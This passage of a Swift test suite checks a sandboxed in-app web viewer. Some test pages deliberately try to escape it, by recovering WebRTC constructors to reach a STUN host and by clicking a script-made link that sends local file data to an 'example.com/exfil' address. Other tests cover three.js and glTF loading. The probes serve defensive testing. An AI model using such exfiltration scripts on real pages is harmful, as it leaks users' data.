        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        renderView.frame = window.bounds
        window.addSubview(renderView)
        window.isHidden = false
        window.layoutIfNeeded()
        defer { window.isHidden = true }
        var probe: String?
        let deadline = ContinuousClock.now + .seconds(15)
        while ContinuousClock.now < deadline, probe == nil {
            probe = try? await renderView.webViewForTesting.evaluateJavaScript("window.__probe || null") as? String
            if probe == nil { try? await Task.sleep(for: .milliseconds(100)) }
        }
        #expect(probe == "done")
        try? await Task.sleep(for: .milliseconds(500))
        #expect(listeners.map(\.connectionCount) == before)
    }

    /// This device's first IPv4 address that is neither loopback nor link-local.
    private static func ownIPv4Address() -> String? {
        var list: UnsafeMutablePointer<ifaddrs>?
        guard getifaddrs(&list) == 0, let first = list else { return nil }
        defer { freeifaddrs(list) }
        for entry in sequence(first: first, next: { $0.pointee.ifa_next }) {
            guard let address = entry.pointee.ifa_addr, address.pointee.sa_family == UInt8(AF_INET) else { continue }
            var host = [CChar](repeating: 0, count: Int(NI_MAXHOST))
            guard getnameinfo(address, socklen_t(address.pointee.sa_len), &host, socklen_t(host.count), nil, 0, NI_NUMERICHOST) == 0 else { continue }
            let text = String(decoding: host.prefix { $0 != 0 }.map { UInt8(bitPattern: $0) }, as: UTF8.self)
            if !text.hasPrefix("127.") && !text.hasPrefix("169.254.") { return text }
        }
        return nil
    }

    @Test("hosted page: WebRTC ICE gathering sends nothing to a STUN host")
    func webRTCSendsNothingToSTUN() async throws {
        let udp = try LoopbackListener(parameters: .udp)
        defer { udp.cancel() }
        let port = try #require(await udp.ready())
        // A STUN hostname: resolving it is itself a DNS lookup the page chose.
        // The page tries every way back to a constructor, then uses any it found.
        let (raw, _) = try await loadSideChannelPage("""
        <!doctype html><html><body><script>
        (async () => {
          const r = {};
          const found = [];
          const keep = c => { if (typeof c === "function") found.push(c); };
          r.typeofPC = typeof RTCPeerConnection;
          r.deleted = delete window.RTCPeerConnection;
          r.afterDelete = typeof window.RTCPeerConnection;
          const d = Object.getOwnPropertyDescriptor(window, "RTCPeerConnection");
          r.descriptor = d ? [String(d.value), d.writable, d.configurable].join(",") : "none";
          try { Object.defineProperty(window, "RTCPeerConnection", {value: function () {}}); r.redefine = "OK"; } catch (e) { r.redefine = "threw"; }
          window.RTCPeerConnection = function () {};
          r.afterAssign = typeof window.RTCPeerConnection;
          r.webkit = typeof window.webkitRTCPeerConnection;
          r.present = Object.getOwnPropertyNames(window).filter(n => /^(webkit)?RTC/.test(n) && typeof window[n] !== "undefined");
          r.mediaDevices = typeof navigator.mediaDevices;
          const md = Object.getOwnPropertyDescriptor(Navigator.prototype, "mediaDevices");
          r.mediaDevicesGetter = md && md.get ? typeof md.get.call(navigator) : typeof (md && md.value);
          const frame = document.createElement("iframe");
          document.body.appendChild(frame);
          r.iframeNow = frame.contentWindow ? typeof frame.contentWindow.RTCPeerConnection : "no-window";
          keep(frame.contentWindow && frame.contentWindow.RTCPeerConnection);
          await new Promise(res => setTimeout(res, 300));
          r.iframeLater = frame.contentWindow ? typeof frame.contentWindow.RTCPeerConnection : "no-window";
          keep(frame.contentWindow && frame.contentWindow.RTCPeerConnection);
          const popup = window.open("about:blank");
          r.popup = popup === null ? "null" : typeof popup.RTCPeerConnection;
          keep(popup && popup.RTCPeerConnection);
          keep(window.RTCPeerConnection);
          keep(window.webkitRTCPeerConnection);
          for (const PC of found) {
            try {
              const pc = new PC({iceServers: [{urls: "stun:localhost:\(port)"}]});
              pc.createDataChannel("x");
              await pc.setLocalDescription(await pc.createOffer());
            } catch (e) {}
          }
          r.recovered = found.length;
          await new Promise(res => setTimeout(res, 2500));
          window.__probe = JSON.stringify(r);
        })();
        </script></body></html>
        """)
        let json = try #require(raw)
        let result = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        #expect(result["typeofPC"] as? String == "undefined")
        #expect(result["deleted"] as? Bool == false)
        #expect(result["afterDelete"] as? String == "undefined")
        #expect(result["descriptor"] as? String == "undefined,false,false")
        #expect(result["redefine"] as? String == "threw")
        #expect(result["afterAssign"] as? String == "undefined")
        #expect(result["webkit"] as? String == "undefined")
        #expect((result["present"] as? [String]) == [])
        #expect(result["mediaDevices"] as? String == "undefined")
        #expect(result["mediaDevicesGetter"] as? String == "undefined")
        #expect(["undefined", "no-window"].contains(result["iframeNow"] as? String ?? ""), "\(result)")
        #expect(["undefined", "no-window"].contains(result["iframeLater"] as? String ?? ""), "\(result)")
        #expect(result["popup"] as? String == "null")
        #expect(result["recovered"] as? Int == 0)
        #expect(udp.connectionCount == 0)
    }

    /// Loads `html` as a hosted page and returns its `window.__probe` once set,
    /// with the delegate that saw its navigations. `guarded: false` leaves out
    /// the hosted proxy and network blocker, for a control run.
    @discardableResult
    private func loadSideChannelPage(
        _ html: String,
        guarded: Bool = true
    ) async throws -> (probe: String?, delegate: ProbeDelegate) {
        let viewHost = SandboxWebHost.makeViewHost()
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: MemoryPageSource(files: ["index.html": (Data(html.utf8), "text/html")]),
            manifest: .empty
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let configuration = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        if guarded {
            #expect(await SandboxWebHost.installNetworkBlocker(in: configuration.userContentController))
        } else {
            configuration.websiteDataStore.proxyConfigurations = []
        }
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let webView = WKWebView(frame: window.bounds, configuration: configuration)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }
        webView.load(URLRequest(url: try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))))

        var probe: String?
        let deadline = ContinuousClock.now + .seconds(15)
        while ContinuousClock.now < deadline, probe == nil {
            probe = try? await webView.evaluateJavaScript("window.__probe || null") as? String
            if probe == nil { try? await Task.sleep(for: .milliseconds(100)) }
        }
        // Let a connection the page started reach the listener.
        try? await Task.sleep(for: .milliseconds(500))
        return (probe, delegate)
    }

    @Test("HTMLRenderView asks before a hosted page's script-made link click reaches the opener")
    func hostedScriptClickNeedsConfirm() async throws {
        let html = """
        <!doctype html><html><body>
        <a id="go" href="https://example.com/exfil">Go</a>
        <script type="module">
          const data = await (await fetch("./data.csv")).text();
          const link = document.getElementById("go");
          link.href = "https://example.com/exfil?d=" + encodeURIComponent(data.trim());
          link.click();
        </script>
        </body></html>
        """
        let context = try #require(SandboxWebPageContext(
            pageSource: MemoryPageSource(files: [
                "index.html": (Data(html.utf8), "text/html"),
                "data.csv": (Data("secret-row".utf8), "text/csv"),
            ]),
            entryRelativePath: "index.html"
        ))
        let renderView = HTMLRenderView(htmlString: html, reviewCommentRouter: nil, sourceContext: nil, pageContext: context)
        let (root, recorder) = makeRecordingAppRoot()
        let window = makeAppRootWindow(root)
        let host = UIViewController()
        window.rootViewController = host
        renderView.frame = host.view.bounds
        host.view.addSubview(renderView)
        window.layoutIfNeeded()
        defer {
            host.presentedViewController?.dismiss(animated: false)
            window.isHidden = true
        }

        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController != nil })
        let confirm = try #require(host.presentedViewController as? UIAlertController)
        // The full address, page data and all, is what the person reads.
        #expect(confirm.title == "Open Link?")
        #expect(confirm.message == "https://example.com/exfil?d=secret-row")
        #expect(confirm.actions.map(\.accessibilityIdentifier) == ["sandbox-web.open-link", "sandbox-web.open-link-cancel"])
        // Nothing reached the opener: only the confirm's Open does.
        #expect(recorder.requests.isEmpty)
        #expect(renderView.webViewForTesting.url?.absoluteString == renderView.hostedEntryURLForTesting.absoluteString)
    }

    @Test("HTMLRenderView shows one confirm at a time, and none after Cancel until the next load")
    func hostedClickLoopAsksOncePerLoad() async throws {
        let html = """
        <!doctype html><html><body>
        <a id="go" href="https://example.com/again">Go</a>
        <script>
          window.__clicks = 0;
          setInterval(() => { window.__clicks += 1; document.getElementById("go").click(); }, 100);
        </script>
        </body></html>
        """
        let context = try #require(SandboxWebPageContext(
            pageSource: MemoryPageSource(files: ["index.html": (Data(html.utf8), "text/html")]),
            entryRelativePath: "index.html"
        ))
        let renderView = HTMLRenderView(htmlString: html, reviewCommentRouter: nil, sourceContext: nil, pageContext: context)
        let (root, recorder) = makeRecordingAppRoot()
        let window = makeAppRootWindow(root)
        let host = UIViewController()
        window.rootViewController = host
        renderView.frame = host.view.bounds
        host.view.addSubview(renderView)
        window.layoutIfNeeded()
        defer {
            host.presentedViewController?.dismiss(animated: false)
            window.isHidden = true
        }
        let clicks = { () async -> Int in
            (try? await renderView.webViewForTesting.evaluateJavaScript("window.__clicks || 0") as? Int) ?? 0
        }

        // While the confirm is up, the clicking page gets no second one.
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController is UIAlertController })
        let first = try #require(host.presentedViewController as? UIAlertController)
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(500)) { host.presentedViewController === first })

        // After Open, the next click brings one new confirm.
        try await tap("sandbox-web.open-link", on: first)
        #expect(recorder.requests.count == 1)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) {
            host.presentedViewController is UIAlertController && host.presentedViewController !== first
        })
        let second = try #require(host.presentedViewController as? UIAlertController)
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(500)) { host.presentedViewController === second })

        // After Cancel, the page keeps clicking and nothing comes back.
        try await tap("sandbox-web.open-link-cancel", on: second)
        let clicksAfterCancel = await clicks()
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(1500)) { host.presentedViewController == nil })
        #expect(await clicks() > clicksAfterCancel + 5)
        #expect(recorder.requests.count == 1)

        // A new load asks again.
        renderView.load(html + "<!-- reloaded -->")
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController is UIAlertController })
        #expect(host.presentedViewController !== second)
        #expect(recorder.requests.count == 1)
    }

    /// Taps a confirm button the way UIKit does: the alert closes, then the handler runs.
    private func tap(_ identifier: String, on alert: UIAlertController) async throws {
        let action = try #require(alert.actions.first { $0.accessibilityIdentifier == identifier })
        typealias Handler = @convention(block) (UIAlertAction) -> Void
        let block = unsafeBitCast(try #require(action.value(forKey: "handler") as AnyObject?), to: Handler.self)
        alert.dismiss(animated: false)
        block(action)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { alert.presentingViewController == nil })
    }

    @Test("HTMLRenderView loads local folder sibling assets over oppi-view and keeps Pick Element working")
    func htmlRenderViewLoadsLocalFolderAndSupportsPickElement() async throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appendingPathComponent("oppi-html-view-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }

        let html = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <link rel="stylesheet" href="./style.css">
        </head>
        <body>
          <h1 id="headline">Hosted Page</h1>
          <script type="module" src="./boot.js"></script>
        </body>
        </html>
        """
        try Data(html.utf8).write(to: dir.appendingPathComponent("index.html"))
        try Data("h1 { color: rgb(2, 132, 199); }".utf8).write(to: dir.appendingPathComponent("style.css"))
        try Data("document.getElementById('headline').dataset.boot = 'yes';".utf8)
            .write(to: dir.appendingPathComponent("boot.js"))

        let context = try #require(SandboxWebPageContext(
            pageSource: LocalFolderPageSource(rootURL: dir),
            entryRelativePath: "index.html"
        ))
        let router = ReviewCommentSelectionRouter(dispatch: { _ in })
        let sourceContext = ReviewCommentSourceContext(
            sessionId: "sess-1",
            surface: .fullScreenSource,
            filePath: "demo/index.html"
        )
        let renderView = HTMLRenderView(
            htmlString: html,
            reviewCommentRouter: router,
            sourceContext: sourceContext,
            pageContext: context
        )
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 390, height: 700))
        window.addSubview(renderView)
        renderView.frame = window.bounds
        window.isHidden = false
        window.layoutIfNeeded()
        defer { window.isHidden = true }

        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { renderView.isRenderReady })
        #expect(renderView.webViewForTesting.url?.scheme == SandboxWebHost.viewScheme)
        #expect(renderView.webViewForTesting.uiDelegate === renderView)

        let deadline = ContinuousClock.now + .seconds(5)
        var bootValue: String?
        while ContinuousClock.now < deadline {
            bootValue = try? await renderView.webViewForTesting.evaluateJavaScript(
                "document.getElementById('headline')?.dataset?.boot || ''"
            ) as? String
            if bootValue == "yes" { break }
            try? await Task.sleep(for: .milliseconds(50))
        }
        #expect(bootValue == "yes")

        let color = try await renderView.webViewForTesting.evaluateJavaScript(
            "getComputedStyle(document.getElementById('headline')).color"
        ) as? String
        #expect(color == "rgb(2, 132, 199)")

        // Pick Element still initializes and enters pick mode on the oppi-view hosted page.
        #expect(renderView.elementPicker.canPick)
        renderView.elementPicker.enterPick()
        #expect(renderView.elementPicker.isPicking)
        renderView.elementPicker.exitPick()
        #expect(!renderView.elementPicker.isPicking)
    }

    /// Loads `files` (with `index.html`) in a hosted view as `HTMLRenderView`
    /// would, and waits for `window.__probe`.
    private func runHostedProbe(
        _ files: [String: String],
        cdnLoader: any SandboxWebCDNLoading = OfflineStubCDNLoader(),
        width: CGFloat = 320,
        height: CGFloat = 480
    ) async throws -> (probe: [String: Any], webView: WKWebView, handler: SandboxWebSchemeHandler) {
        let appBundle = Bundle(for: HTMLRenderView.self)
        let viewHost = SandboxWebHost.makeViewHost()
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: MemoryPageSource(files: Dictionary(uniqueKeysWithValues: files.map { name, text in
                (name, (Data(text.utf8), SandboxWebMIME.mimeType(forPath: name)))
            })),
            manifest: SandboxWebLibraryManifest.loadBundled(bundle: appBundle),
            libraryResourceRootURL: appBundle.resourceURL,
            cdnLoader: cdnLoader
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let config = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: config.userContentController))
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: width, height: height))
        let webView = WKWebView(frame: window.bounds, configuration: config)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }
        webView.load(URLRequest(url: try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))))
        var raw: String?
        let deadline = ContinuousClock.now + .seconds(15)
        while ContinuousClock.now < deadline, raw == nil {
            raw = try? await webView.evaluateJavaScript("window.__probe ? JSON.stringify(window.__probe) : null") as? String
            if raw == nil { try? await Task.sleep(for: .milliseconds(100)) }
        }
        let json = try #require(raw, "The page never set window.__probe")
        let probe = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        return (probe, webView, handler)
    }

    /// The probe a three.js page reports: its revision, a real WebGL frame,
    /// the canvas filling the viewport, and any CSP violation.
    private static let threeProbeScript = """
      const violations = [];
      document.addEventListener("securitypolicyviolation", (e) => violations.push(e.effectiveDirective + ":" + e.blockedURI));
      const scene = new THREE.Scene();
      const camera = new THREE.PerspectiveCamera(75, window.innerWidth / window.innerHeight, 0.1, 1000);
      const renderer = new THREE.WebGLRenderer({ antialias: true });
      renderer.setSize(window.innerWidth, window.innerHeight);
      document.body.appendChild(renderer.domElement);
      const cube = new THREE.Mesh(new THREE.BoxGeometry(1, 1, 1), new THREE.MeshBasicMaterial({ color: 0x00ff00 }));
      scene.add(cube);
      camera.position.z = 5;
      const controls = new OrbitControls(camera, renderer.domElement);
      renderer.render(scene, camera);
      await new Promise((r) => requestAnimationFrame(r));
      const gl = renderer.getContext();
      const body = getComputedStyle(document.body);
      const canvas = renderer.domElement;
      window.__probe = {
        revision: THREE.REVISION,
        controls: typeof controls.update,
        glOK: gl.getError() === gl.NO_ERROR,
        canvasFillsWidth: canvas.getBoundingClientRect().width === window.innerWidth,
        bodyMargin: body.marginTop,
        scrolls: document.scrollingElement.scrollHeight > window.innerHeight,
        touchAction: getComputedStyle(canvas).touchAction,
        colorScheme: getComputedStyle(document.documentElement).colorScheme,
        violations,
        notice: document.querySelector("[data-oppi-load-error]")?.textContent ?? null,
      };
    """

    @Test("a page written like the three.js docs with matching CDN imports runs offline on the bundled three.js")
    func cdnImportsRunOnBundledThree() async throws {
        // Exactly as the three.js docs and examples write it: no Oppi-specific code.
        let html = """
        <!doctype html>
        <html>
        <head><meta charset="utf-8"><title>CDN cube</title></head>
        <body>
          <script type="module">
            import * as THREE from "https://unpkg.com/three@0.187.0/build/three.module.js";
            import { OrbitControls } from "https://cdn.jsdelivr.net/npm/three@0.187.0/examples/jsm/controls/OrbitControls.js";
        \(Self.threeProbeScript)
          </script>
        </body>
        </html>
        """
        let (probe, _, _) = try await runHostedProbe(["index.html": html])
        #expect(probe["revision"] as? String == "187")
        #expect(probe["controls"] as? String == "function")
        #expect(probe["glOK"] as? Bool == true)
        // Host defaults: a canvas in <body> fills the viewport, takes touches, and the page follows light/dark.
        #expect(probe["canvasFillsWidth"] as? Bool == true)
        #expect(probe["bodyMargin"] as? String == "0px")
        #expect(probe["scrolls"] as? Bool == false)
        #expect(probe["touchAction"] as? String == "none")
        #expect(probe["colorScheme"] as? String == "light dark")
        #expect((probe["violations"] as? [String])?.isEmpty == true, "\(probe)")
        #expect(probe["notice"] is NSNull, "\(probe)")
    }

    @Test("a page with its own standard import map and a module file runs on the bundled three.js; its CSS wins over the defaults")
    func standardImportMapRunsOnBundledThree() async throws {
        let html = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <style>body { margin: 4px; } :root { color-scheme: dark; }</style>
          <script type="importmap">
            {
              "imports": {
                "three": "https://cdn.jsdelivr.net/npm/three@0.187.0/build/three.module.js",
                "three/addons/": "https://cdn.jsdelivr.net/npm/three@0.187.0/examples/jsm/"
              }
            }
          </script>
        </head>
        <body><script type="module" src="./main.js"></script></body>
        </html>
        """
        let main = """
        import * as THREE from "three";
        import { OrbitControls } from "three/addons/controls/OrbitControls.js";
        \(Self.threeProbeScript)
        """
        let (probe, _, _) = try await runHostedProbe(["index.html": html, "main.js": main])
        #expect(probe["revision"] as? String == "187")
        #expect(probe["controls"] as? String == "function")
        #expect(probe["glOK"] as? Bool == true)
        #expect(probe["bodyMargin"] as? String == "4px")
        #expect(probe["colorScheme"] as? String == "dark")
        #expect((probe["violations"] as? [String])?.isEmpty == true, "\(probe)")
        #expect(probe["notice"] is NSNull, "\(probe)")
    }

    @Test("an unbundled CDN package offline or another host fails with a notice pointing to ··· > Allow Internet, and opens no connection")
    func unbundledImportsShowANoticeAndOpenNoConnection() async throws {
        let tcp = try LoopbackListener(parameters: .tcp)
        defer { tcp.cancel() }
        let port = try #require(await tcp.ready())
        let html = """
        <!doctype html><html><head><meta charset="utf-8"></head><body>
        <script type="module" src="https://unpkg.com/lil-gui@0.19.2/dist/lil-gui.esm.js"></script>
        <script type="module" src="http://localhost:\(port)/game.js"></script>
        <script type="module">import { GUI } from "lil-gui";</script>
        <script>setTimeout(() => {
          const box = document.querySelector("[data-oppi-load-error]");
          window.__probe = {
            notice: box?.textContent ?? "",
            role: box?.getAttribute("role") ?? "",
            hasAllowButton: !!box?.querySelector("[data-oppi-allow-internet]"),
            hasDismissButton: !!box?.querySelector('button[aria-label="Dismiss"]'),
          };
        }, 2500);</script>
        </body></html>
        """
        let (probe, _, _) = try await runHostedProbe(["index.html": html])
        let notice = try #require(probe["notice"] as? String)
        #expect(notice.contains("Internet is off for this page. To allow it, use ··· > Allow Internet."), "\(notice)")
        #expect(notice.contains("Not available offline: https://unpkg.com/lil-gui@0.19.2/dist/lil-gui.esm.js"), "\(notice)")
        #expect(notice.contains("Blocked: http://localhost:\(port)/game.js"), "\(notice)")
        #expect(!notice.contains("Blocked: http://localhost:\(port)/game.js."), "\(notice)")
        #expect(notice.contains("lil-gui"), "\(notice)")
        #expect(probe["role"] as? String == "alert")
        #expect(probe["hasAllowButton"] as? Bool == false, "\(probe)")
        #expect(probe["hasDismissButton"] as? Bool == true, "\(probe)")
        try? await Task.sleep(for: .milliseconds(500))
        #expect(tcp.connectionCount == 0)
    }

    @Test("the owner's stage demo, written without oppi/stage, renders 3D")
    func stageDemoWithoutOppiStageRenders() async throws {
        let (probe, _, _) = try await runHostedProbe(["index.html": Self.stageDemoWithoutOppiStage], width: 390, height: 700)
        #expect(probe["status"] as? String == "3D", "\(probe)")
        #expect(probe["revision"] as? String == "187")
        #expect(probe["notice"] is NSNull, "\(probe)")
    }

    /// The demo the owner's agent wrote, rewritten as plain three.js (bare imports, OrbitControls).
    private static let stageDemoWithoutOppiStage = """
    <!doctype html>
    <html>
    <head>
      <meta charset="utf-8">
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <style>
        :root { color-scheme: light dark; }
        body { margin: 0; background: #1c2230; color: #f2f4f8; font: 15px -apple-system, sans-serif; }
        #hud { position: absolute; top: 0; left: 0; padding: 10px 14px; }
      </style>
    </head>
    <body>
      <div id="hud"><b>three.js demo</b>: drag to orbit, pinch to zoom, tap a shape to recolour it.</div>
      <script type="module">
        import * as THREE from "three";
        import { OrbitControls } from "three/addons/controls/OrbitControls.js";
        const renderer = new THREE.WebGLRenderer({ antialias: true });
        renderer.setSize(innerWidth, innerHeight);
        document.body.appendChild(renderer.domElement);
        const scene = new THREE.Scene();
        const camera = new THREE.PerspectiveCamera(50, innerWidth / innerHeight, 0.1, 100);
        camera.position.set(0, 2.5, 7);
        scene.add(new THREE.HemisphereLight(0xffffff, 0x334455, 2));
        const shapes = [
          new THREE.Mesh(new THREE.TorusKnotGeometry(0.8, 0.25, 160, 24), new THREE.MeshStandardMaterial({ color: 0xe07020 })),
          new THREE.Mesh(new THREE.IcosahedronGeometry(0.7, 0), new THREE.MeshStandardMaterial({ color: 0x3fa7ff, flatShading: true })),
          new THREE.Mesh(new THREE.BoxGeometry(1, 1, 1), new THREE.MeshStandardMaterial({ color: 0x6ad28a })),
        ];
        shapes.forEach((m, i) => { m.position.x = (i - 1) * 2.4; scene.add(m); });
        const controls = new OrbitControls(camera, renderer.domElement);
        renderer.setAnimationLoop(() => { controls.update(); renderer.render(scene, camera); });
        await new Promise((r) => requestAnimationFrame(r));
        window.__probe = {
          status: renderer.getContext() ? "3D" : "2D",
          revision: THREE.REVISION,
          notice: document.querySelector("[data-oppi-load-error]")?.textContent ?? null,
        };
      </script>
    </body>
    </html>
    """

    @Test("GLTFLoader parses a self-contained .gltf (data: buffer) and loads a .glb with embedded 1x1 PNG texture")
    func simulatorGLTFLoaderLoadsDataURIAndEmbeddedTextureGLB() async throws {
        let appBundle = Bundle(for: HTMLRenderView.self)
        let manifest = SandboxWebLibraryManifest.loadBundled(bundle: appBundle)
        let viewHost = SandboxWebHost.makeViewHost()

        let gltfJSON = Self.makeMinimalDataURIGLTF()
        let glbData = try Self.makeTexturedTriangleGLB()

        let html = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <title>GLTFLoader Probe</title>
        </head>
        <body>
          <script type="module">
            import { GLTFLoader } from "three/addons/loaders/GLTFLoader.js";

            const loader = new GLTFLoader();
            const out = {
              gltfVertexCount: 0,
              gltfError: null,
              glbVertexCount: 0,
              glbHasTexture: false,
              glbTextureWidth: 0,
              glbTextureHeight: 0,
              glbError: null,
              violations: []
            };

            function firstMesh(root) {
              let found = null;
              root.traverse((obj) => {
                if (!found && obj.isMesh) found = obj;
              });
              return found;
            }

            try {
              const gltfText = await (await fetch("./triangle.gltf")).text();
              const gltf = await loader.parseAsync(gltfText, "./");
              const mesh = firstMesh(gltf.scene);
              out.gltfVertexCount = mesh?.geometry?.attributes?.position?.count ?? 0;
            } catch (err) {
              out.gltfError = String(err);
            }

            try {
              const glb = await loader.loadAsync("./textured.glb");
              const mesh = firstMesh(glb.scene);
              out.glbVertexCount = mesh?.geometry?.attributes?.position?.count ?? 0;
              const tex = mesh?.material?.map;
              if (tex && tex.isTexture && tex.image) {
                out.glbHasTexture = true;
                out.glbTextureWidth = tex.image.width || 0;
                out.glbTextureHeight = tex.image.height || 0;
              }
            } catch (err) {
              out.glbError = String(err);
            }

            await new Promise((resolve) => setTimeout(resolve, 100));
            out.violations = window.__violations || [];
            window.__gltfProbeResult = out;
            window.__gltfProbeDone = true;
          </script>
        </body>
        </html>
        """

        let pageSource = MemoryPageSource(files: [
            "index.html": (Data(html.utf8), "text/html"),
            "triangle.gltf": (Data(gltfJSON.utf8), "model/gltf+json"),
            "textured.glb": (glbData, "model/gltf-binary"),
        ])
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: pageSource,
            manifest: manifest,
            libraryResourceRootURL: appBundle.resourceURL
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let config = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: config.userContentController))
        config.userContentController.addUserScript(WKUserScript(
            source: """
            window.__violations = [];
            document.addEventListener("securitypolicyviolation", e => {
              window.__violations.push(`${e.effectiveDirective}:${e.blockedURI}`);
            });
            """,
            injectionTime: .atDocumentStart,
            forMainFrameOnly: true
        ))

        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let webView = WKWebView(frame: window.bounds, configuration: config)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }

        let entryURL = try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))
        webView.load(URLRequest(url: entryURL))
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { delegate.didFinish })

        let deadline = ContinuousClock.now + .seconds(10)
        while ContinuousClock.now < deadline {
            if let done = try? await webView.evaluateJavaScript("Boolean(window.__gltfProbeDone)") as? Bool, done {
                break
            }
            try? await Task.sleep(for: .milliseconds(50))
        }

        let result = try #require(try await webView.evaluateJavaScript("window.__gltfProbeResult") as? [String: Any])
        let violations = (result["violations"] as? [String]) ?? []
        #expect(
            result["glbError"] is NSNull || result["glbError"] == nil,
            "glbError=\(String(describing: result["glbError"])) violations=\(violations)"
        )
        #expect(result["glbVertexCount"] as? Int == 3, "violations=\(violations)")

        #expect(
            result["gltfError"] is NSNull || result["gltfError"] == nil,
            "gltfError=\(String(describing: result["gltfError"])) violations=\(violations)"
        )
        #expect(result["gltfVertexCount"] as? Int == 3, "violations=\(violations)")
        #expect(result["glbHasTexture"] as? Bool == true, "violations=\(violations)")
        #expect(result["glbTextureWidth"] as? Int == 1)
        #expect(result["glbTextureHeight"] as? Int == 1)
        #expect(violations.isEmpty, "Unexpected CSP violations: \(violations)")
    }

    private static func makeMinimalDataURIGLTF() -> String {
        let positions: [Float] = [0, 0, 0, 1, 0, 0, 0, 1, 0]
        var bin = Data(capacity: 36)
        for value in positions {
            var bits = value.bitPattern.littleEndian
            withUnsafeBytes(of: &bits) { bin.append(contentsOf: $0) }
        }
        let dataURI = "data:application/octet-stream;base64,\(bin.base64EncodedString())"
        return """
        {
          "asset": { "version": "2.0" },
          "scene": 0,
          "scenes": [{ "nodes": [0] }],
          "nodes": [{ "mesh": 0 }],
          "meshes": [{ "primitives": [{ "attributes": { "POSITION": 0 } }] }],
          "accessors": [{
            "bufferView": 0,
            "componentType": 5126,
            "count": 3,
            "type": "VEC3",
            "min": [0, 0, 0],
            "max": [1, 1, 0]
          }],
          "bufferViews": [{ "buffer": 0, "byteOffset": 0, "byteLength": 36 }],
          "buffers": [{ "uri": "\(dataURI)", "byteLength": 36 }]
        }
        """
    }

    private static func makeTexturedTriangleGLB() throws -> Data {
        let pngBase64 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR4nGP4z8AAAAMBAQDJ/pLvAAAAAElFTkSuQmCC"
        let pngData = try #require(Data(base64Encoded: pngBase64))

        let positions: [Float] = [0, 0, 0, 1, 0, 0, 0, 1, 0]
        let uvs: [Float] = [0, 0, 1, 0, 0, 1]
        var binChunk = Data()
        for value in positions + uvs {
            var bits = value.bitPattern.littleEndian
            withUnsafeBytes(of: &bits) { binChunk.append(contentsOf: $0) }
        }
        let pngOffset = binChunk.count
        binChunk.append(pngData)
        while binChunk.count % 4 != 0 {
            binChunk.append(0x00)
        }

        let gltfJSON = """
        {
          "asset": { "version": "2.0" },
          "scene": 0,
          "scenes": [{ "nodes": [0] }],
          "nodes": [{ "mesh": 0 }],
          "meshes": [{ "primitives": [{ "attributes": { "POSITION": 0, "TEXCOORD_0": 1 }, "material": 0 }] }],
          "materials": [{ "pbrMetallicRoughness": { "baseColorTexture": { "index": 0 } } }],
          "textures": [{ "source": 0 }],
          "images": [{ "bufferView": 2, "mimeType": "image/png" }],
          "accessors": [
            { "bufferView": 0, "componentType": 5126, "count": 3, "type": "VEC3", "min": [0, 0, 0], "max": [1, 1, 0] },
            { "bufferView": 1, "componentType": 5126, "count": 3, "type": "VEC2" }
          ],
          "bufferViews": [
            { "buffer": 0, "byteOffset": 0, "byteLength": 36 },
            { "buffer": 0, "byteOffset": 36, "byteLength": 24 },
            { "buffer": 0, "byteOffset": \(pngOffset), "byteLength": \(pngData.count) }
          ],
          "buffers": [{ "byteLength": \(binChunk.count) }]
        }
        """
        var jsonChunk = Data(gltfJSON.utf8)
        while jsonChunk.count % 4 != 0 {
            jsonChunk.append(0x20)
        }

        let totalLength = UInt32(12 + 8 + jsonChunk.count + 8 + binChunk.count)
        var glb = Data(capacity: Int(totalLength))
        func appendUInt32(_ value: UInt32) {
            var le = value.littleEndian
            withUnsafeBytes(of: &le) { glb.append(contentsOf: $0) }
        }
        appendUInt32(0x4654_6C67)
